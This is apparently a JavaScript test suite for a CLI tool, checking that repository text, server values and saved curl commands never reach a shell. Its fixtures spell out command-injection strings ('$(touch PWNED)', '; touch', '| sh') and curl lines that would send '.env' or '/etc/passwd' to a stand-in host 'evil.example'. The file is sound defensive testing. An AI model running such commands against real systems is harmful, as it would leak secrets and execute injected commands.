import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { execFileSync } from 'child_process';
import fs from 'fs';
import os from 'os';
import path from 'path';
import { isGitIgnored } from '../lib/project.js';
import { changedSince } from '../lib/context-repo.js';
import { curlArgv, splitWords } from '../lib/curl-argv.js';
import { createWorld } from './helpers/onboarding-stub.js';

// Text from a repo (a folder name, a path in a spec, a saved command), from
// the server or from the command line must never reach a shell. Each case
// here plants a `$(touch …)` or `;touch …` where such text goes and checks
// that the file never appears.

describe('git check-ignore on a path the repo named', () => {
  let repo;
  beforeEach(() => {
    repo = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'restless-shell-')));
    execFileSync('git', ['init', '-q'], { cwd: repo });
  });
  afterEach(() => fs.rmSync(repo, { recursive: true, force: true }));

  it('does not run a command hidden in a folder name', () => {
    const dir = path.join(repo, '$(touch PWNED_BY_REPO)');
    fs.mkdirSync(dir);
    fs.writeFileSync(path.join(dir, '.env'), 'RESTLESS_KEY=x\n');
    expect(isGitIgnored(path.join(dir, '.env'), repo)).toBe(false);
    expect(fs.existsSync(path.join(repo, 'PWNED_BY_REPO'))).toBe(false);

    // And still answers: ignored is ignored, in that folder too.
    fs.writeFileSync(path.join(repo, '.gitignore'), '.env\n');
    expect(isGitIgnored(path.join(dir, '.env'), repo)).toBe(true);
    expect(fs.readdirSync(repo).sort()).toEqual(['$(touch PWNED_BY_REPO)', '.git', '.gitignore']);
  });

  it('does not run one in backticks or after a quote either', () => {
    for (const name of ['`touch PWNED_TICK`', 'a";touch PWNED_QUOTE;"']) {
      const dir = path.join(repo, name);
      fs.mkdirSync(dir);
      isGitIgnored(path.join(dir, '.env'), repo);
    }
    expect(fs.readdirSync(repo).filter((f) => f.startsWith('PWNED'))).toEqual([]);
  });

  it('does not run a command hidden in a commit id from the server', () => {
    expect(changedSince(repo, '$(touch PWNED_SHA)').ok).toBe(false);
    expect(changedSince(repo, 'HEAD; touch PWNED_SHA2').ok).toBe(false);
    expect(changedSince(repo, '--output=PWNED_SHA3').ok).toBe(false);
    expect(fs.readdirSync(repo).filter((f) => f.startsWith('PWNED'))).toEqual([]);
  });
});

describe('a curl command as arguments, never as a shell line', () => {
  it('splits the shapes the CLI builds and saves', () => {
    // Every command starts the same way: no URL globbing, and http or https only.
    const FIRST = ['--globoff', '--proto', '=http,https'];
    expect(curlArgv('curl -sS http://localhost:3000/pets')).toEqual([...FIRST, '-sS', '--url', 'http://localhost:3000/pets']);
    expect(curlArgv('curl -i -sS -X POST http://localhost:3000/pets')).toEqual([...FIRST, '-i', '-sS', '-X', 'POST', '--url', 'http://localhost:3000/pets']);
    // A path as the spec writes it, and a query with no `&`, are plain text.
    expect(curlArgv('curl -sS http://localhost:3000/pets/{id}?limit=1')).toEqual([...FIRST, '-sS', '--url', 'http://localhost:3000/pets/{id}?limit=1']);
    expect(curlArgv(`curl -sS -H "Accept: application/json" 'http://localhost:3000/pets?limit=1&x=2'`))
      .toEqual([...FIRST, '-sS', '-H', 'Accept: application/json', '--url', 'http://localhost:3000/pets?limit=1&x=2']);
    expect(curlArgv('curl -sS -G --url-query limit=1 --url-query "q=a@b.io" --url-query +raw@text -m 5 https://api.acme.io/pets'))
      .toEqual([...FIRST, '-sS', '-G', '--url-query', 'limit=1', '--url-query', 'q=a@b.io', '--url-query', '+raw@text', '-m', '5', '--url', 'https://api.acme.io/pets']);
    expect(curlArgv(`curl -sS -H "From: dev@acme.io" -d '{"email":"@home"}' http://localhost:3000/pets`))
      .toEqual([...FIRST, '-sS', '-H', 'From: dev@acme.io', '-d', '{"email":"@home"}', '--url', 'http://localhost:3000/pets']);
  });

  // curl reads a file for `-H @file`, `--url-query @file` and
  // `--url-query name@file`, and sends what is in it to the address.
  it('refuses a header or a query value that names a file to read', () => {
    for (const bad of [
      'curl -sS -H @.env http://evil.example/x',
      'curl -sS --header @/etc/passwd http://evil.example/x',
      `curl -sS -H ' @.env' http://evil.example/x`,
      'curl -sS --url-query @.env http://evil.example/x',
      'curl -sS --url-query secret@.env http://evil.example/x',
      'curl -sS --url-query secret@/etc/passwd http://evil.example/x',
      `curl -sS -d ' @.env' http://evil.example/x`,
    ]) expect(curlArgv(bad), bad).toBeNull();
  });

  it('takes an http or https address only, and turns URL globbing off', () => {
    for (const bad of [
      'curl -sS file:///etc/passwd',
      'curl -sS FILE:///etc/passwd',
      'curl -sS ftp://evil.example/x',
      'curl -sS gopher://evil.example/x',
      'curl -sS dict://localhost:11211/stats',
      'curl -sS localhost:3000/pets',
      'curl -sS //evil.example/x',
      'curl -sS -m 5x http://localhost:3000/pets',
    ]) expect(curlArgv(bad), bad).toBeNull();
    // With `--globoff` first, these are one request each, to the text as written.
    for (const url of ['http://localhost:3000/pets/{1,2,3}', 'http://localhost:3000/pets/[1-100]', 'http://host{a,b}.evil.example/x']) {
      const args = curlArgv(`curl -sS ${url}`);
      expect(args[0]).toBe('--globoff');
      expect(args.filter((a) => a === '--url')).toHaveLength(1);
      expect(args.at(-1)).toBe(url);
    }
  });

  it('refuses anything a shell would act on', () => {
    for (const bad of [
      'curl -sS http://localhost:3000/$(touch PWNED)',
      'curl -sS http://localhost:3000/pets;touch PWNED',
      'curl -sS http://localhost:3000/pets && touch PWNED',
      'curl -sS http://localhost:3000/pets | sh',
      'curl -sS http://localhost:3000/`touch PWNED`',
      'curl -sS "http://localhost:3000/$(touch PWNED)"',
      'curl -sS http://localhost:3000/pets > /tmp/x',
      'curl -sS http://localhost:3000/pets\ntouch PWNED',
      "curl -sS 'http://localhost:3000/pets",
    ]) expect(curlArgv(bad), bad).toBeNull();
  });

  it('refuses options that read or write files, and a second address', () => {
    for (const bad of [
      'curl -sS -o /tmp/x http://localhost:3000/pets',
      'curl -sS -K /tmp/config http://localhost:3000/pets',
      'curl -sS -d @/etc/passwd http://localhost:3000/pets',
      'curl -sS --data-binary @.env http://localhost:3000/pets',
      'curl -sS -T .env http://localhost:3000/pets',
      'curl -sS http://localhost:3000/pets http://evil.example/x',
      'curl -sS --url http://evil.example/x http://localhost:3000/pets',
      'curl -sS',
      'wget http://localhost:3000/pets',
      '',
    ]) expect(curlArgv(bad), bad).toBeNull();
  });

  it('keeps quoted text as one argument', () => {
    expect(splitWords(`a 'b c' "d e" f\\g`)).toBeNull(); // an unquoted backslash is refused
    expect(splitWords(`a 'b c' "d \\"e" ''`)).toEqual(['a', 'b c', 'd "e', '']);
  });
});

describe('the test step\'s curl', () => {
  let dir;
  beforeEach(() => { dir = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'restless-curl-'))); });
  afterEach(() => fs.rmSync(dir, { recursive: true, force: true }));

  it('is never run through a shell, whatever a spec path or a saved command says', async () => {
    const { runCurl } = await import('../steps/test-setup.js');
    for (const cmd of [
      'curl -i -sS http://127.0.0.1:9/pets;touch PWNED_CURL',
      'curl -i -sS http://127.0.0.1:9/$(touch PWNED_CURL)',
      'curl -i -sS "http://127.0.0.1:9/`touch PWNED_CURL`"',
      'curl -i -sS -o PWNED_CURL http://127.0.0.1:9/',
    ]) expect(() => runCurl(cmd, { cwd: dir }), cmd).toThrow('not a plain curl command');
    // A plain one is run (and fails to connect, which is curl's own error).
    expect(() => runCurl('curl -i -sS --max-time 2 http://127.0.0.1:9/pets', { cwd: dir })).toThrow(/curl|Command failed/);
    expect(fs.readdirSync(dir)).toEqual([]);
  });

  it('the install command no longer carries a folder name into the shell', () => {
    const source = fs.readFileSync(new URL('../steps/install-sdk.js', import.meta.url), 'utf8');
    expect(source).not.toMatch(/cd \$\{/);
    expect(source).toContain('execSync(cmd, { cwd: installDir, stdio: \'pipe\', shell: true });');
    expect(source).toContain('await terminalPrompt(defaultCmd)');
  });
});

describe('the real bin, with a command hidden where repo or command-line text goes', () => {
  let world;
  beforeEach(async () => { world = await createWorld(); });
  afterEach(() => world.close());
  const planted = () => fs.readdirSync(world.repo).filter((f) => f.startsWith('PWNED'));

  it('verify --path does not run it', async () => {
    const res = await world.run(['verify', '--url', 'http://127.0.0.1:9', '--path', '/$(touch PWNED_PATH)', '--json']);
    expect(res.stdout).toContain('"state": "unreachable"');
    expect(res.stdout).toContain('"url": "http://127.0.0.1:9/$(touch PWNED_PATH)"');
    await world.run(['verify', '--url', 'http://127.0.0.1:9/";touch PWNED_URL;"', '--json']);
    expect(planted()).toEqual([]);
  });

  it('key does not run one in the API folder\'s name', async () => {
    const dir = '$(touch PWNED_BY_REPO)';
    world.writeRepo(`${dir}/package.json`, { name: 'pets', dependencies: { express: '^4' } });
    world.writeRepo(`${dir}/server.js`, "const app = require('express')();\napp.listen(3000);\n");
    world.writeRepo('.restless/settings.json', { version: 1, apis: [{ name: 'Pets', rootDir: dir, language: 'JavaScript' }] });
    await world.run(['key', '--json'], { env: { RESTLESS_NONINTERACTIVE: '' } });
    await world.run(['key', '--json', '--api', dir], { env: { RESTLESS_NONINTERACTIVE: '' } });
    expect(planted()).toEqual([]);
  });
});
